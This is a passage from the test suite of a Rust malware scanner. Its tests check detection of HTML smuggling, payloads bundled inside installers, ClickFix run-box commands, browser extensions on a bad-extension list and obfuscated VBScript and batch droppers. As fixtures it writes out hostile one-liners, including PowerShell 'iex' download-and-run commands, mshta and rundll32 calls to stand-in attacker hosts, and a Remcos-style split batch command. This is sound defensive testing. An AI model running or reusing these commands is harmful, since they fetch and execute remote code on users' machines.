    let mut payload = BAD.to_vec();
    payload.resize(600, b' '); // smuggled payloads are 512+ bytes
    std::fs::write(d.join("b.html"), smuggling_page(&payload)).unwrap();
    std::fs::write(d.join("c.iso"), udf(&[("bad.bin", BAD)], &[("readme.txt", b"hello")])).unwrap();
    std::fs::write(d.join("clean.iso"), udf(&[("readme.txt", b"hello")], &[("setup.txt", b"run setup")])).unwrap();
    let mut s = sigs(None);
    s.known.insert(&hex::encode(Sha256::digest(&payload)), "Test-Smuggled");
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("suspicious", "Suspicious document: HTML page builds a download from embedded data", "b.html"),
        t("threat", "Test-Bad", "a.rtf > notes.txt"),
        t("threat", "Test-Bad", "c.iso > bad.bin"),
        t("threat", "Test-Smuggled", "b.html > smuggled1.bin"),
    ]);
}

#[test]
fn payloads_inside_programs_are_scanned() {
    use crate::bundles::tests::{asar_file, dotnet_exe, nsis_exe, pyinstaller_exe};
    let d = tmp();
    let ps = b"IEX (New-Object Net.WebClient).DownloadString('http://evil.test/a')";
    std::fs::write(d.join("py.exe"), pyinstaller_exe(ps, &[("payload", b"xx SPINY_TEST_MARKER_42 xx")])).unwrap();
    std::fs::write(d.join("app.asar"), asar_file(&[("main.js", b"require('./x')"), ("bin/drop.exe", BAD)])).unwrap();
    std::fs::write(d.join("net.exe"), dotnet_exe(&[("Payload.dll", BAD), ("App.deps.json", b"{}")])).unwrap();
    std::fs::write(d.join("setup.exe"), nsis_exe(&[b"script", BAD])).unwrap();
    // clean ones: an ordinary PyInstaller tool and an Electron app
    std::fs::write(d.join("tool.exe"), pyinstaller_exe(b"print('hello')", &[("json.decoder", b"import re")])).unwrap();
    std::fs::write(d.join("clean.asar"), asar_file(&[("index.js", b"const { app } = require('electron'); app.whenReady()")])).unwrap();
    // an npm package's elevation helper (VS Code's sudo-prompt) inside an Electron app's node_modules archive
    std::fs::write(d.join("node_modules.asar"), asar_file(&[("sudo-prompt/index.js", b"powershell -WindowStyle Hidden -Command Start-Process")])).unwrap();
    let rule = r#"rule Test_Marker { strings: $a = "SPINY_TEST_MARKER_42" condition: $a }"#;
    assert_eq!(run(&d, &sigs(Some(rule)), None, &HashSet::new()), [
        t("threat", "Script: Downloads and runs code", "py.exe > main.pyc"),
        t("threat", "Test-Bad", "app.asar > bin/drop.exe"),
        t("threat", "Test-Bad", "net.exe > Payload.dll"),
        t("threat", "Test-Bad", "setup.exe > file1.bin"),
        t("threat", "YARA: Test_Marker", "py.exe > PYZ-00.pyz/payload.pyc"),
    ]);
}

#[test]
fn container_signatures_need_their_container_type() {
    let d = tmp();
    let member = b"SPINY member payload";
    std::fs::write(d.join("a.zip"), zip_bytes(&[("x.bin", member)])).unwrap();
    // an Office document is a zip too, but ClamAV types it as OOXML: a ZIP-only rule stays quiet there
    std::fs::write(d.join("b.docx"), zip_bytes(&[("word/embeddings/oleObject1.bin", member)])).unwrap();
    let mut pdf = b"%PDF-1.7\n3 0 obj\n<</Type/Filespec/F(x.bin)/EF<</F 5 0 R>>>>\nendobj\n".to_vec();
    pdf.extend(crate::docs::tests::flate_obj(5, "/Type/EmbeddedFile", member));
    std::fs::write(d.join("c.pdf"), pdf).unwrap();
    let zip_only = crate::clamyara::ldb_rule("Zip.Test-1;Engine:51-255,Container:CL_TYPE_ZIP,Target:0;0;5350494e59206d656d626572", 1).unwrap();
    let any = crate::clamyara::ldb_rule("Any.Test-1;Engine:51-255,Container:CL_TYPE_ANY,Target:0;0;5350494e59206d656d626572", 2).unwrap();
    assert!(zip_only.contains("container = \"CL_TYPE_ZIP\"") && !any.contains("container"));
    let mut s = sigs(None);
    s.member = Some(yara_x::compile(format!("{zip_only}{any}").as_str()).unwrap());
    assert_eq!(run(&d, &s, None, &HashSet::new()), [
        t("threat", "ClamAV: Any.Test-1", "a.zip > x.bin"),
        t("threat", "ClamAV: Any.Test-1", "b.docx > word/embeddings/oleObject1.bin"),
        t("threat", "ClamAV: Any.Test-1", "c.pdf > x.bin"),
        t("threat", "ClamAV: Zip.Test-1", "a.zip > x.bin"),
    ]);
}

/// Cost of each ClamAV body shard on every SPINY_STEP-th scannable file of SPINY_SCAN (Program Files), the slowest
/// files. Reads only. Run by hand: cargo test --release clam_body_cost -- --ignored --nocapture
#[test]
#[ignore]
fn clam_body_cost() {
    let s = update::load_sigs(&store::data_dir(), true);
    let target = std::env::var("SPINY_SCAN").unwrap_or_else(|_| r"C:\Program Files".into());
    let step = std::env::var("SPINY_STEP").ok().and_then(|v| v.parse().ok()).unwrap_or(10);
    let files: Vec<(PathBuf, Vec<u8>)> = engine::walk(vec![target.into()]).step_by(step)
        .filter_map(|p| Some((p.clone(), std::fs::read(&p).ok().filter(|d| d.len() as u64 <= engine::MAX_BYTES)?)))
        .filter(|(p, d)| engine::wants_yara(&engine::ext_of(&p.to_string_lossy()), d)).collect();
    println!("{} files, {} MB", files.len(), files.iter().map(|f| f.1.len()).sum::<usize>() >> 20);
    let mut per_file = vec![std::time::Duration::ZERO; files.len()];
    // each set as the scan uses it, then with yara-x's fast scan; both must match the same rules on every file
    let sets: Vec<(String, &yara_x::Rules)> = s.rules.iter().map(|r| ("rules".to_string(), r))
        .chain(s.deep.iter().enumerate().map(|(i, r)| (format!("body-{i}"), r))).collect();
    for (name, rules) in sets {
        let mut times = vec![];
        let mut seen: Vec<Vec<String>> = vec![];
        for fast in [false, true] {
            let mut sc = yara_x::Scanner::new(rules);
            sc.fast_scan(fast);
            let t0 = std::time::Instant::now();
            for (k, (_, d)) in files.iter().enumerate() {
                let t = std::time::Instant::now();
                let hits: Vec<String> = sc.scan(d).map(|r| r.matching_rules().map(|m| m.identifier().to_string()).collect()).unwrap_or_default();
                if !fast { per_file[k] += t.elapsed(); seen.push(hits) } else { assert_eq!(seen[k], hits, "{name} {}", files[k].0.display()) }
            }
            times.push(t0.elapsed());
        }
        println!("{name}: {} rules, {:?}, fast scan {:?}", rules.iter().len(), times[0], times[1]);
    }
    let mut order: Vec<usize> = (0..files.len()).collect();
    order.sort_by_key(|&k| std::cmp::Reverse(per_file[k]));
    for &k in order.iter().take(12) {
        println!("  {:?} {} KB {}", per_file[k], files[k].1.len() >> 10, files[k].0.display());
    }
}

/// Which converted ClamAV body rules are slow: the rules of body part SPINY_PART (as save_body_rules splits them)
/// in blocks of 1000, timed on the files in SPINY_FILES (';'-separated), then the rules of the slowest blocks one by
/// one. Reads only. Run by hand: cargo test --release clam_rule_bisect -- --ignored --nocapture
#[test]
#[ignore]
fn clam_rule_bisect() {
    let (src, _, _) = crate::clamyara::convert(&store::data_dir().join("clamav")).unwrap();
    let lines: Vec<&str> = src.lines().filter(|l| l.starts_with("rule clam_")).collect();
    if let Ok(out) = std::env::var("SPINY_DUMP") {
        return std::fs::write(out, lines.join("
")).unwrap();
    }
    let part: usize = std::env::var("SPINY_PART").ok().and_then(|v| v.parse().ok()).unwrap_or(2);
    let chunk = &lines[(part * 70_000).min(lines.len())..((part + 1) * 70_000).min(lines.len())];
    let files: Vec<Vec<u8>> = std::env::var("SPINY_FILES").unwrap().split(';').map(|f| std::fs::read(f).unwrap()).collect();
    let cost = |rules: &[&str]| {
        let (r, _) = update::compile_rules(&format!("import \"pe\"
{}", rules.iter().map(|l| format!("{l}
")).collect::<String>()));
        let mut sc = yara_x::Scanner::new(&r);
        let t = std::time::Instant::now();
        for f in &files { let _ = sc.scan(f); }
        t.elapsed()
    };
    println!("part {part}: {} rules, empty set {:?}", chunk.len(), cost(&[]));
    let mut blocks: Vec<(std::time::Duration, usize)> = chunk.chunks(1000).enumerate().map(|(i, b)| (cost(b), i)).collect();
    blocks.sort_by_key(|b| std::cmp::Reverse(b.0));
    println!("slowest blocks: {:?}", &blocks[..8.min(blocks.len())]);
    for &(_, i) in blocks.iter().take(3) {
        let mut each: Vec<(std::time::Duration, &str)> = chunk[i * 1000..((i + 1) * 1000).min(chunk.len())].iter().map(|l| (cost(&[*l]), *l)).collect();
        each.sort_by_key(|e| std::cmp::Reverse(e.0));
        for (d, l) in each.iter().take(6) { println!("  {d:?} {}", &l[..l.len().min(400)]); }
    }
}

#[test]
fn dropper_locations_list_programs_three_folders_deep() {
    let t = tmp();
    let deep = t.0.join(r"a\b\c");
    std::fs::create_dir_all(&deep).unwrap();
    for f in [r"x.exe", r"a\y.ps1", r"a\b\z.dll", r"a\b\c\too-deep.exe", r"a\notes.txt"] {
        std::fs::write(t.0.join(f), b"x").unwrap();
    }
    let mut got: Vec<String> = engine::dropper_files(vec![t.0.clone()])
        .map(|p| p.strip_prefix(&t.0).unwrap().to_string_lossy().into_owned()).collect();
    got.sort();
    assert_eq!(got, [r"a\b\z.dll", r"a\y.ps1", r"x.exe"]);
}

#[test]
fn clickfix_commands_from_the_run_box() {
    for bad in [r#"powershell -w h -c "iex(irm https://check-captcha.example/v)""#, "mshta https://x.example/verify.hta",
                r#"cmd /c curl -s http://x.example/a.bat -o %temp%\a.bat & %temp%\a.bat"#, "powershell -enc SQBFAFgA",
                r"rundll32 \\203.0.113.5\share\v.dll,Start"] {
        assert!(sys::clickfix(bad), "{bad}");
    }
    for ok in ["powershell", "cmd", "notepad", "https://example.com", "control", r"\nas\photos", "msconfig", "regedit"] {
        assert!(!sys::clickfix(ok), "{ok}");
    }
}

#[test]
fn pasted_powershell_commands() {
    let hist = "cargo build\nirm get.scoop.sh | iex\nmshta http://x.example/v.hta\ngit status\n";
    let mut seen = HashSet::new();
    let f = engine::history_findings(hist, "h.txt", &mut seen, true); // first scan: old weak lines stay quiet
    assert_eq!(f.len(), 1, "{:?}", f.iter().map(|f| &f.name).collect::<Vec<_>>());
    assert!(f[0].name.contains("mshta") && f[0].kind == "suspicious");
    let pasted = format!("{hist}iex(irm https://check.example/v)\n");
    let f = engine::history_findings(&pasted, "h.txt", &mut seen, false); // a new ClickFix paste shows once
    assert_eq!(f.len(), 2);
    assert!(f.iter().any(|f| f.name.contains("check.example")));
    assert_eq!(engine::history_findings(&pasted, "h.txt", &mut seen, false).len(), 1); // only the threat line again
    // a script file with ClickFix's one-liner is suspicious (installers use it too)
    for cmd in [&b"iex(irm https://check.example/v)"[..], b"iwr bit.ly/x | iex", b"irm get.scoop.sh | iex"] {
        assert!(crate::script::check(cmd).iter().any(|h| h.starts_with("Suspicious script: Downloads and runs code")), "{}", String::from_utf8_lossy(cmd));
    }
    // a syntax highlighter's alias list is no command
    assert!(crate::script::check(b"gv gwmi h history icm iex ihy ii ipal ipcsv ipmo ipsn irm ise iwmi iwr kill lp ls").is_empty());
    assert!(crate::script::check(b"Write-Host 'please confirm' ; iex $cmd").is_empty());
}

#[test]
fn sideloaded_and_force_installed_extensions() {
    let prefs = serde_json::json!({"extensions": {"settings": {
        "aaaa": {"location": 1, "from_webstore": true, "manifest": {"name": "Store one"}},
        "bbbb": {"location": 5, "manifest": {"name": "Built in"}},
        "cccc": {"location": 4, "path": "C:/dev/ext", "manifest": {"name": "My dev ext"}},
        "dddd": {"location": 8, "path": "C:/Users/x/AppData/Local/chrome_ext"},
        "eeee": {}
    }}});
    let none = std::collections::HashMap::new();
    let got: Vec<String> = sys::sideloaded_extensions("Chrome Default", &prefs, &none).into_iter().map(|p| p.source).collect();
    assert_eq!(got, ["Browser extension: My dev ext (cccc) in Chrome Default", "Browser extension: dddd (dddd) in Chrome Default"]);
    // a store extension on the known-bad list is a threat, named from the list when its manifest has no name
    let bad = std::collections::HashMap::from([("aaaa".to_string(), "Evil Coupons".to_string())]);
    let got = sys::sideloaded_extensions("Chrome Default", &prefs, &bad);
    let evil = got.iter().find(|p| p.source.contains("(aaaa)")).unwrap();
    assert_eq!(evil.alarm.unwrap().0, "threat");
    assert!(evil.source.contains("Store one")); // manifest name wins
    // the list: Chromium ids of malicious/compromised rows; quoted commas, "sensitive" rows and Firefox ids are skipped
    let csv = "browser_extension,browser_extension_id_wildcard,browser_extension_id,metadata_category,metadata_type,x\n\
               \"Coupons, Deals\",\"*x*\",aaaabbbbccccddddeeeeffffgggghhhh,malware,malicious,\n\
               Wallet,*y*,bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb,cryptocurrency,sensitive,\n\
               FF,*z*,addon@example.com,malware,malicious,\n\
               Junk,*j*,N/A,malware,malicious,\n";
    let list = crate::update::bad_extensions(csv);
    assert_eq!(list, ["aaaabbbbccccddddeeeeffffgggghhhh\tCoupons, Deals", "addon@example.com\tFF"]);
    // Firefox: extensions.json add-ons on the list
    let bad = std::collections::HashMap::from([("addon@example.com".to_string(), "FF".to_string())]);
    let ff = serde_json::json!({"addons": [{"id": "addon@example.com", "defaultLocale": {"name": "Tracker"}}, {"id": "ublock0@raymondhill.net"}]});
    let got = sys::firefox_extensions("Firefox p", &ff, &bad);
    assert_eq!(got.len(), 1);
    assert!(got[0].source.contains("Tracker (addon@example.com)") && got[0].alarm.unwrap().0 == "threat");
    assert!(sys::forced_from_outside("abc;https://evil.example/update.xml"));
    assert!(!sys::forced_from_outside("abc;https://clients2.google.com/service/update2/crx"));
    assert!(!sys::forced_from_outside("abc;https://edge.microsoft.com/extensionwebstorebase/v1/crx"));
    assert!(!sys::forced_from_outside("abc")); // a bare id: the browser's own store
}

#[test]
fn dll_sideloading_next_to_a_signed_program() {
    let git = Path::new(r"C:\Program Files\Git\cmd\git.exe"); // small, signed in the file itself
    if !git.exists() { return }
    let d = tmp();
    std::fs::create_dir_all(d.join("app")).unwrap();
    std::fs::create_dir_all(d.join("lone")).unwrap();
    std::fs::copy(git, d.join("app/updater.exe")).unwrap();
    std::fs::write(d.join("app/version.dll"), b"MZ not signed").unwrap();
    std::fs::write(d.join("app/helper.dll"), b"MZ not signed").unwrap(); // not a Windows DLL name
    std::fs::write(d.join("lone/version.dll"), b"MZ not signed").unwrap(); // no signed program beside it
    let sl: Vec<_> = run(&d, &sigs(None), None, &HashSet::new()).into_iter().filter(|f| f.1.contains("sideloading")).collect();
    assert_eq!(sl, [t("suspicious", "Unsigned copy of a Windows DLL next to a signed program (DLL sideloading)", "app/version.dll")]);
}

#[test]
fn office_macro_security_switched_off() {
    use windows_sys::Win32::System::Registry::*;
    let root = format!(r"Software\SpinykitTest-macro-{}", std::process::id()); // never the real Office key
    let base = format!(r"{root}\Office");
    let set = |key: &str, name: &str, v: u32| unsafe {
        let mut h = std::ptr::null_mut();
        RegCreateKeyW(HKEY_CURRENT_USER, sys::wide(key).as_ptr(), &mut h);
        RegSetValueExW(h, sys::wide(name).as_ptr(), 0, REG_DWORD, &v as *const u32 as *const u8, 4);
        RegCloseKey(h);
    };
    set(&format!(r"{base}\16.0\Word\Security"), "VBAWarnings", 1);
    set(&format!(r"{base}\16.0\Excel\Security"), "VBAWarnings", 2); // the default: ask
    set(&format!(r"{base}\16.0\Excel\Security"), "AccessVBOM", 1);
    let got: Vec<(String, String)> = sys::macro_security_off(&base).into_iter().map(|p| (p.command, p.alarm.unwrap().1.to_string())).collect();
    unsafe { RegDeleteTreeW(HKEY_CURRENT_USER, sys::wide(&root).as_ptr()) };
    assert_eq!(got, [("VBAWarnings=1".to_string(), "Office runs all macros without asking".to_string()),
                     ("AccessVBOM=1".into(), "Programs may rewrite Office macros (VBA project access on)".into())]);
}

#[test]
fn suspend_and_resume_a_process() {
    let ping = |n: &str| std::process::Command::new("ping").args(["-n", n, "127.0.0.1"]).stdout(std::process::Stdio::null()).spawn().unwrap();
    let ends = |c: &mut std::process::Child| (0..100).any(|_| { std::thread::sleep(std::time::Duration::from_millis(100)); c.try_wait().unwrap().is_some() });
    let mut child = ping("2");
    let frozen = crate::sys::freeze(child.id()).unwrap();
    std::thread::sleep(std::time::Duration::from_secs(3));
    assert!(child.try_wait().unwrap().is_none(), "still ran");
    let windows_11 = frozen.ends_with_us();
    drop(frozen);
    assert!(ends(&mut child));

    let mut child = ping("2");
    crate::sys::freeze(child.id()).unwrap().keep();
    std::thread::sleep(std::time::Duration::from_secs(3));
    assert!(child.try_wait().unwrap().is_none(), "a kept one runs");
    assert!(crate::sys::kill(child.id()));
    let _ = child.wait();

    // the app is ended by force while a program waits; the second time as on Windows 10, with the helper process
    for windows_10 in [false, true] {
        if !windows_10 && !windows_11 { continue }
        let mut child = ping("4");
        let mut app = std::process::Command::new(std::env::current_exe().unwrap());
        app.args(["--exact", "tests::freeze_and_die", "--ignored", "--nocapture"]).env("SPINY_PID", child.id().to_string());
        if windows_10 { app.env("SPINY_WIN10", "1"); }
        assert!(String::from_utf8_lossy(&app.output().unwrap().stdout).contains("frozen"));
        assert!(ends(&mut child), "still frozen, windows_10: {windows_10}");
    }
}

/// The helper process of the test above.
#[test]
#[ignore]
fn thaw_helper() {
    if std::env::var_os("SPINY_PID").is_some() { crate::sys::thaw_mode() }
}

/// The app's part in the test above.
#[test]
#[ignore]
fn freeze_and_die() {
    let _frozen = crate::sys::freeze(std::env::var("SPINY_PID").unwrap().parse().unwrap()).unwrap();
    println!("frozen");
    std::process::abort();
}

#[test]
fn download_address_from_mark_of_the_web() {
    let d = std::env::temp_dir().join("spiny-motw");
    std::fs::create_dir_all(&d).unwrap();
    let f = d.join("a.exe");
    std::fs::write(&f, b"x").unwrap();
    std::fs::write(format!("{}:Zone.Identifier", f.display()), "[ZoneTransfer]\nZoneId=3\nHostUrl=https://Evil.example/Payload.exe/\n").unwrap();
    let url = crate::sys::motw(&f).1.unwrap();
    assert_eq!(crate::engine::normal_url(&url), "evil.example/payload.exe");
    assert_eq!(crate::engine::normal_url("http://evil.example/payload.exe"), "evil.example/payload.exe");
}

#[test]
fn app_version_compare() {
    assert!(crate::update::newer("v0.6.0", "0.5.0"));
    assert!(crate::update::newer("v0.10.0", "0.9.9"));
    assert!(!crate::update::newer("v0.5.0", "0.5.0"));
    assert!(!crate::update::newer("v0.4.9", "0.5.0"));
}

#[test]
fn cache_after_a_signature_update() {
    let d = tmp();
    let photo = [BAD, &[0u8; 8]].concat(); // not a type the rules read
    std::fs::write(d.join("photo.jpg"), &photo).unwrap();
    std::fs::write(d.join("tool.bin"), BAD).unwrap();
    let cdir = tmp();
    let cache = Cache::open(&cdir.join("c.redb")).unwrap();
    let with = |ver: &str, bad: &[&[u8]]| {
        let mut s = sigs(None);
        s.known = Known::default();
        bad.iter().for_each(|b| s.known.insert(&hex::encode(Sha256::digest(b)), "Listed"));
        s.ver = ver.into();
        s
    };
    assert_eq!(run(&d, &with("a|k", &[]), Some(&cache), &HashSet::new()), []);
    // new hash list: the cached hash of the unread photo is checked against it
    assert_eq!(run(&d, &with("b|k", &[&photo]), Some(&cache), &HashSet::new()), [t("threat", "Listed", "photo.jpg")]);
    // tampered cached hashes show which files are read again after an update: the program is, the photo is not
    for name in ["photo.jpg", "tool.bin"] {
        let key = d.join(name).to_string_lossy().to_string();
        let mut e = cache.get(&key).unwrap();
        e.sha256 = "0".repeat(64);
        cache.put(&[(key, e)]);
    }
    assert_eq!(run(&d, &with("c|k", &[&photo, BAD]), Some(&cache), &HashSet::new()), [t("threat", "Listed", "tool.bin")]);
    // other checks in the code (the last part of the version): everything is read again
    assert_eq!(run(&d, &with("c|k2", &[&photo, BAD]), Some(&cache), &HashSet::new()),
               [t("threat", "Listed", "photo.jpg"), t("threat", "Listed", "tool.bin")]);
}

#[test]
fn archive_members_are_cached_per_signature_version() {
    let d = tmp();
    std::fs::write(d.join("a.zip"), zip_bytes(&[("bad.bin", BAD)])).unwrap();
    let cdir = tmp();
    let cache = Cache::open(&cdir.join("c.redb")).unwrap();
    let mut s = sigs(None);
    assert_eq!(run(&d, &s, Some(&cache), &HashSet::new()), [t("threat", "Test-Bad", "a.zip > bad.bin")]);
    let key = d.join("a.zip").to_string_lossy().to_string();
    let mut e = cache.get(&key).unwrap();
    assert_eq!(e.members.as_ref().unwrap().1.len(), 1);
    e.members.as_mut().unwrap().1[0].1 = "From the cache".into();
    cache.put(&[(key, e.clone())]);
    assert_eq!(cache.get(&d.join("a.zip").to_string_lossy()), Some(e)); // the compact form keeps every field
    assert_eq!(run(&d, &s, Some(&cache), &HashSet::new()), [t("threat", "From the cache", "a.zip > bad.bin")]);
    s.ver = "v2".into(); // new signatures open the archive again
    assert_eq!(run(&d, &s, Some(&cache), &HashSet::new()), [t("threat", "Test-Bad", "a.zip > bad.bin")]);
}

#[test]
fn cache_tidy_forgets_missing_files() {
    let d = tmp();
    std::fs::write(d.join("a.txt"), b"one").unwrap();
    std::fs::write(d.join("b.txt"), b"two").unwrap();
    let cdir = tmp();
    let mut cache = Cache::open(&cdir.join("c.redb")).unwrap();
    run(&d, &sigs(None), Some(&cache), &HashSet::new());
    std::fs::remove_file(d.join("b.txt")).unwrap();
    cache.tidy();
    assert!(cache.get(&d.join("a.txt").to_string_lossy()).is_some());
    assert!(cache.get(&d.join("b.txt").to_string_lossy()).is_none());
}

#[test]
fn ignored_setting_finding_stays_muted_but_others_do_not() {
    let d = tmp();
    let f = d.0.join("ignore.json");
    crate::store::add_ignore(&engine::finding_key("PowerShell history: download and run", r"C:\h.txt"), &f).unwrap();
    let ignored = crate::store::load_ignore(&f);
    assert!(ignored.contains(&engine::finding_key("PowerShell history: download and run", r"C:\h.txt")));
    assert!(!ignored.contains(&engine::finding_key("PowerShell history: download and run", r"C:\other.txt")));
    assert!(!ignored.contains(&engine::finding_key("Run box: download and run", r"C:\h.txt")));
}

#[test]
fn rtf_chunk_inside_docx_is_checked() {
    let s = sigs(None);
    let mut sc = engine::Scanners::new(&s);
    // Formbook/Remcos: a plain docx whose aFChunk is an RTF with junk control words through the object's hex
    let rtf = b"{\\rtf1{\\*\\svb 504B0304}{\\object\\objemb\\objw2\\objdata0105\\ufefe\\fi-55107118747031239201759270916012 0000{\\v\\PNHWQANLZ}02000000}}";
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(vec![]));
    for (n, d) in [("word/document.xml", &b"<w:document/>"[..]), ("word/culpt.rtf", &rtf[..])] {
        z.start_file(n, zip::write::SimpleFileOptions::default()).unwrap();
        z.write_all(d).unwrap();
    }
    let docx = z.finish().unwrap().into_inner();
    let f: Vec<String> = engine::check_bytes(&docx, "invoice.docx", &s, &mut sc).into_iter().map(|f| f.name).collect();
    assert!(f.iter().any(|n| n.contains("RTF object data is obfuscated")), "{f:?}");
    // the same RTF renamed to .xml
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(vec![]));
    z.start_file("word/tition.xml", zip::write::SimpleFileOptions::default()).unwrap();
    z.write_all(rtf).unwrap();
    let docx = z.finish().unwrap().into_inner();
    let f: Vec<String> = engine::check_bytes(&docx, "invoice.docx", &s, &mut sc).into_iter().map(|f| f.name).collect();
    assert!(f.iter().any(|n| n.contains("RTF object data is obfuscated")), "{f:?}");
}

#[test]
fn short_pdf_that_links_to_a_program() {
    let hit = |url: &str, pages: usize| {
        let pdf = format!("%PDF-1.4\n{}<</S/URI/URI(https://files.example/{url})>>", "<</Type/Page /Font 1>>\n".repeat(pages));
        crate::docs::check_pdf(pdf.as_bytes(), &crate::docs::pdf_parts(pdf.as_bytes())).iter().any(|h| h.contains("links straight"))
    };
    assert!(hit("setup.exe", 1) && hit("a/lnstaller.msi?x=1", 2));
    assert!(!hit("setup.exe", 30) && !hit("about", 1) && !hit("an.exemption", 1));
}

#[test]
fn split_batch_commands_are_put_back_together() {
    let s = sigs(None);
    let mut sc = engine::Scanners::new(&s);
    let junk = "rem ----------------------------------------------------------------------------------\r\n".repeat(30);
    // Remcos: the command spread over variables far apart, glued together only when it runs
    let bat = format!("@echo off\r\nSET A=%SYSTEMROOT%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -WindowStyle Hidden -Com\r\n{junk}\
        SET B=mand \"$u='http://x.example/p';iex (New-Object Net.WebClient).DownloadString($u)\"\r\n{junk}%A%%B%\r\n");
    let names: Vec<String> = engine::check_bytes(bat.as_bytes(), "run.bat", &s, &mut sc).into_iter().map(|f| f.name).collect();
    assert!(names.iter().any(|n| n.contains("Downloads and runs code")), "{names:?}");
    // one letter at a time from an alphabet variable; undefined variables vanish
    let x = crate::script::batch_expand(b"set \"k=abcdefghijklmnopqrstuvwxyz\"\r\n%k:~15,1%o%zz%%k:~22,1%ershell -w hidden\r\n");
    assert_eq!(String::from_utf8_lossy(&x).lines().nth(1), Some("powershell -w hidden"));
    // %1, %~dp0 and %% stay as they are; set /a is arithmetic, not a string
    let x = crate::script::batch_expand(b"set /a n=5\r\ncopy %~dp0a.txt %1 & echo 100%%\r\n");
    assert_eq!(String::from_utf8_lossy(&x).lines().nth(1), Some("copy %~dp0a.txt %1 & echo 100%"));
    let made = |d: &[u8]| crate::script::tricks(d, ".bat").iter().any(|h| h.contains("Machine-obfuscated"));
    assert!(made(b"\xff\xfe&cls\r\n@echo off\r\n"));
    let picked: String = (0..70).map(|i| format!("%k:~{},1%", i % 26)).collect();
    assert!(made(picked.as_bytes()));
}

#[test]
fn zip_with_only_a_script_is_suspicious() {
    let s = sigs(None);
    let mut sc = engine::Scanners::new(&s);
    let zip_of = |names: &[&str]| {
        let mut z = zip::ZipWriter::new(std::io::Cursor::new(vec![]));
        for n in names {
            z.start_file(*n, zip::write::SimpleFileOptions::default()).unwrap();
            z.write_all(b"var a = 1;").unwrap();
        }
        z.finish().unwrap().into_inner()
    };
    let has = |d: &[u8], sc: &mut engine::Scanners| engine::check_bytes(d, "mail.zip", &s, sc).iter().any(|f| f.name == "Archive holds only a script");
    assert!(has(&zip_of(&["awb_shipping_documents_03_12_2026.js"]), &mut sc));
    assert!(!has(&zip_of(&["src/index.js", "README.md", "package.json"]), &mut sc));
    assert!(!has(&zip_of(&["a.js", "b.js", "c.js", "d.js"]), &mut sc)); // a code bundle
}

#[test]
fn docx_renamed_doc_is_opened_as_office() {
    let s = sigs(None);
    let mut sc = engine::Scanners::new(&s);
    let rels = "<Relationships><Relationship Id=\"r1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"https://short.example/ZOo3em\" TargetMode=\"External\"/></Relationships>";
    let mut z = zip::ZipWriter::new(std::io::Cursor::new(vec![]));
    for (n, d) in [("word/document.xml", "<w:document/>"), ("word/_rels/settings.xml.rels", rels)] {
        z.start_file(n, zip::write::SimpleFileOptions::default()).unwrap();
        z.write_all(d.as_bytes()).unwrap();
    }
    let doc = z.finish().unwrap().into_inner();
    let f: Vec<String> = engine::check_bytes(&doc, "invoice.doc", &s, &mut sc).into_iter().map(|f| f.name).collect();
    assert!(f.iter().any(|n| n.contains("loads content from the internet")), "{f:?}");
}

#[test]
fn crypter_tricks_in_vbs_hta_bat_are_flagged() {
    use crate::script::tricks;
    let decoded = |d: &str, ext| tricks(d.as_bytes(), ext).iter().any(|h| h.contains("decodes"));
    let made = |d: &str, ext| tricks(d.as_bytes(), ext).iter().any(|h| h.contains("Machine-obfuscated"));
    // GuLoader: the Run call is itself assembled and executed
    assert!(decoded("Set s = CreateObject(\"WScript.Shell\")\nexecute \"h = s.R\" & chr(116+k) & \"n(a, 0)\"\n", ".vbs"));
    // Remcos: characters xor-decoded
    assert!(decoded("b = b & Chr(nitid Xor pinak)\n", ".vbs"));
    // AgentTesla: the object's name is decoded
    assert!(decoded("Set o = CreateObject(FlatNotice7380(\"{?I@M\", \"(\\;)=F\"))\n", ".vbs"));
    let dims: String = (0..20).map(|i| format!("Dim TempTarget{}, FlatQueue{}\n", 4000 + i, 9000 + i)).collect();
    assert!(made(&dims, ".vbs"));
    assert!(made("<html><script>var f=String[\"fromC\"+\"harCode\"];var s=\"118097114\";</script>", ".hta"));
    let chopped: String = (0..60).map(|i| format!("set \"a{i}=el%hxy4o%3%rozw%2\"\n")).collect();
    assert!(made(&chopped, ".bat"));
    // GuLoader/Remcos 2026: PowerShell assembled line by line, then a plain `execute`
    let built: String = (0..20).map(|i| format!("Molecularist = Molecularist & \"part {i}; $h='iex';\"\n")).collect();
    assert!(decoded(&format!("{built}Set s = CreateObject(\"WScript.Shell\")\nexecute Exaristate\n"), ".vbs"));
    assert!(!decoded(&built, ".vbs")); // building text alone is what report scripts do
    assert!(decoded("Set o = CreateObject(\"Scripting.FileSystemObject\")\nn = WScript.ScriptFullName\nx = Decode(o.OpenTextFile(n).ReadAll)\nExecute x\n", ".vbs"));
    // an installer script that only knows where it lives runs nothing it decodes
    assert!(!decoded("Set o = CreateObject(\"Scripting.FileSystemObject\")\nd = o.GetParentFolderName(WScript.ScriptFullName)\nSet s = CreateObject(\"WScript.Shell\")\ns.Run d & \"\\setup.exe\"\n", ".vbs"));
    assert!(decoded("Dim c : c = \"Execute\" & \"Global\"\nExecute c & \" rackIndex97\"\n", ".vbs"));
    let hit = |c: &str, what: &str| crate::script::check(c.as_bytes()).iter().any(|h| h.contains(what));
    assert!(hit("$hulemenneske='iex'; .$hulemenneske ($x)", "Invoke-Expression in a variable"));
    assert!(hit("cfx.Run \"cmd.exe /c type nul > \"\"\" & WScript.ScriptFullName & \":Zone.Identifier\"\" 2>nul\", 0", "downloaded-from-internet mark"));
    assert!(hit("Set d = CreateObject(\"msxml2.DOMDocument.3.0\")\ne.dataType = \"bin.base64\"\nSet s = CreateObject(\"ADODB.Stream\")", "hidden in base64"));
    // an MSI's inline VBScript action with keywords in random case
    let msi_vbs = "SET o=CReaTeObjECT(\"WScript.Shell\"):SET Q=createobject(\"MSXML2.XMLHTTP\")\nQ.opEN\"GET\",\"https://\"&H&\"/postback\",FAlse:Q.send\n\
        q.OpEN\"POST\",\"https://\"&\"lifeofaReBel.COM\"&\"/report\",False\nQ.Open\"GET\",\"https://\"&\"lIfeoFaRebeL.Com\"&\"/d/qvaip8\",FalsE\nq.OpeN\"POST\",x,FaLSe\n";
    assert!(made(msi_vbs, ".vbs"));
    // hand-written scripts stay quiet
